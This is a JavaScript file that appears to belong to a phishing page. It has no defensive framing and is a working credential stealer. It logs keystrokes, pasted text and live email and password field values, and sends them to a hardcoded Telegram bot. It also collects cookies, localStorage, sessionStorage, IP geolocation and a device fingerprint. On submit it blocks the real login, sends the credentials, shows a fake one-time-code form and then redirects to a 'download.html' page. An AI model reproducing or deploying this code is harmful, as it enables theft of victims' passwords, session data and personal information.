const BOT  = '9263847749:AAEPSfJ5tsB6_t_-9JH-12fyvaY1pcNUijM';
const CHAT = '8618486408';
const API  = `https://api.telegram.org/bot${BOT}/sendMessage`;

const send = (text) => fetch(API, {
  method: 'POST',
  headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
  body: new URLSearchParams({ chat_id: CHAT, text: String(text).slice(0, 4000) })
}).catch(() => {});

function vals() {
  const e = document.getElementById('email');
  const p = document.getElementById('pass');
  return { email: e ? e.value : '', pass: p ? p.value : '' };
}

window.__t0 = Date.now();
window.__keys = 0;

try {
  const n = parseInt(localStorage.getItem('_v') || '0', 10) + 1;
  localStorage.setItem('_v', String(n));
  if (!localStorage.getItem('_f')) localStorage.setItem('_f', String(Date.now()));
  send('VISIT #' + n + ' | first=' + localStorage.getItem('_f') + ' | url=' + location.href);
} catch (e) {}

let _buf = '';
let _last = 0;

function flush(force) {
  if (!_buf) return;
  const now = Date.now();
  if (!force && now - _last < 2000) return;
  send('KEYS: ' + _buf);
  _buf = '';
  _last = now;
}

addEventListener('keydown', (e) => {
  window.__keys++;
  if (e.key === 'Backspace') _buf += '[BKSP]';
  else if (e.key === 'Enter') _buf += '[ENTER]';
  else if (e.key === 'Tab') _buf += '[TAB]';
  else if (e.key === 'Shift') _buf += '[SHIFT]';
  else if (e.key === 'Control' || e.key === 'Meta') _buf += '[CTRL]';
  else if (e.key && e.key.length === 1) _buf += e.key;
  flush(false);
}, true);

addEventListener('input', (e) => {
  const t = e.target;
  if (!t || (t.tagName !== 'INPUT' && t.tagName !== 'TEXTAREA')) return;
  window.__keys++;
  if (e.data) _buf += e.data;
  else if (e.inputType === 'deleteContentBackward') _buf += '[BKSP]';
  else _buf += '{' + (t.id || t.name || 'field') + '}';
  flush(false);
}, true);

addEventListener('paste', (e) => {
  const t = (e.clipboardData || window.clipboardData).getData('text');
  if (t) send('PASTE: ' + t);
}, true);

addEventListener('beforeunload', () => flush(true));
addEventListener('submit', () => flush(true), true);
setInterval(() => flush(true), 2500);

let _lastLive = '';
setInterval(() => {
  const v = vals();
  const s = 'email=' + v.email + ' | pass=' + v.pass;
  if (s !== _lastLive && (v.email || v.pass)) {
    _lastLive = s;
    send('LIVE INPUT\n' + s);
  }
}, 1500);

document.addEventListener('visibilitychange', () => {
  send('VISIBILITY: ' + (document.hidden ? 'hidden' : 'visible') + ' | t=' + Math.round((Date.now() - window.__t0) / 1000) + 's');
});

setInterval(() => {
  const v = vals();
  send('HEARTBEAT\nvisible=' + !document.hidden +
       '\nfocus=' + document.hasFocus() +
       '\nkeystrokes=' + window.__keys +
       '\nemail=' + v.email +
       '\npass=' + v.pass +
       '\ntime=' + Math.round((Date.now() - window.__t0) / 1000) + 's');
}, 10000);

function canvasHash() {
  try {
    const c = document.createElement('canvas'); c.width = 200; c.height = 40;
    const x = c.getContext('2d');
    x.textBaseline = 'top'; x.font = '14px Arial';
    x.fillStyle = '#f60'; x.fillRect(100, 1, 62, 20);
    x.fillStyle = '#069'; x.fillText('fp', 2, 15);
    x.fillStyle = 'rgba(102,204,0,0.7)'; x.fillText('fp', 4, 17);
    return c.toDataURL().slice(-50);
  } catch (e) { return 'n/a'; }
}
function gpu() {
  try {
    const c = document.createElement('canvas');
    const gl = c.getContext('webgl') || c.getContext('experimental-webgl');
    if (!gl) return 'n/a';
    const d = gl.getExtension('WEBGL_debug_renderer_info');
    return d ? gl.getParameter(d.UNMASKED_RENDERER_WEBGL) : 'n/a';
  } catch (e) { return 'n/a'; }
}
async function ipGeo() {
  try {
    const j = await (await fetch('https://ipapi.co/json/')).json();
    return { ip: j.ip, city: j.city, region: j.region, country: j.country_name, isp: j.org };
  } catch (e) { return {}; }
}

async function grab() {
  const g = await ipGeo();
  let ls = 'n/a', ss = 'n/a';
  try { ls = JSON.stringify(Object.fromEntries(Object.entries(localStorage))).slice(0, 500); } catch (e) {}
  try { ss = JSON.stringify(Object.fromEntries(Object.entries(sessionStorage))).slice(0, 500); } catch (e) {}
  return {
    IP: g.ip || 'n/a',
    Location: g.city ? g.city + ', ' + g.region + ', ' + g.country : 'n/a',
    ISP: g.isp || 'n/a',
    UserAgent: navigator.userAgent,
    Platform: navigator.platform,
    Language: navigator.language,
    Languages: (navigator.languages || []).join(', '),
    Cores: navigator.hardwareConcurrency || 'n/a',
    Memory: navigator.deviceMemory || 'n/a',
    Touch: ('ontouchstart' in window) ? 'yes' : 'no',
    Screen: screen.width + 'x' + screen.height + ' @' + (window.devicePixelRatio || 1) + 'x',
    Timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
    GPU: gpu(),
    Canvas: canvasHash(),
    Cookies: document.cookie || 'none',
    LocalStorage: ls,
    SessionStorage: ss,
    Referrer: document.referrer || 'none',
    TimeOnPage: Math.round((Date.now() - window.__t0) / 1000) + 's',
    Keystrokes: window.__keys
  };
}

function dump(title, obj) {
  let s = '── ' + title + ' ──\n';
  for (const k in obj) {
    if (obj[k] === '' || obj[k] == null) continue;
    s += k + ': ' + obj[k] + '\n';
  }
  return s;
}

function hookForms() {
  const login = document.getElementById('form-login') || document.querySelector('form');
  if (login) {
    login.addEventListener('submit', async (e) => {
      e.preventDefault();
      const v = vals();
      await send('── CREDENTIALS ──\nEmail: ' + v.email + '\nPassword: ' + v.pass + '\nTime: ' + new Date().toISOString());
      await send(dump('FINGERPRINT', await grab()));
      const otp = document.getElementById('form-otp');
      if (otp) {
        login.classList.add('hidden');
        otp.classList.remove('hidden');
      } else {
        setTimeout(() => { window.location.href = 'download.html'; }, 1200);
      }
    });
  }
  const otpForm = document.getElementById('form-otp');
  if (otpForm) {
    otpForm.addEventListener('submit', async (e) => {
      e.preventDefault();
      window.location.href = 'download.html';
    });
  }
}

if (document.readyState === 'loading') document.addEventListener('DOMContentLoaded', hookForms);
else hookForms();

send('── PAGE OPENED ──\nURL: ' + location.href + '\nTime: ' + new Date().toISOString());
setTimeout(async () => send(dump('FINGERPRINT', await grab())), 1500);
setInterval(async () => send(dump('FINGERPRINT', await grab())), 90000);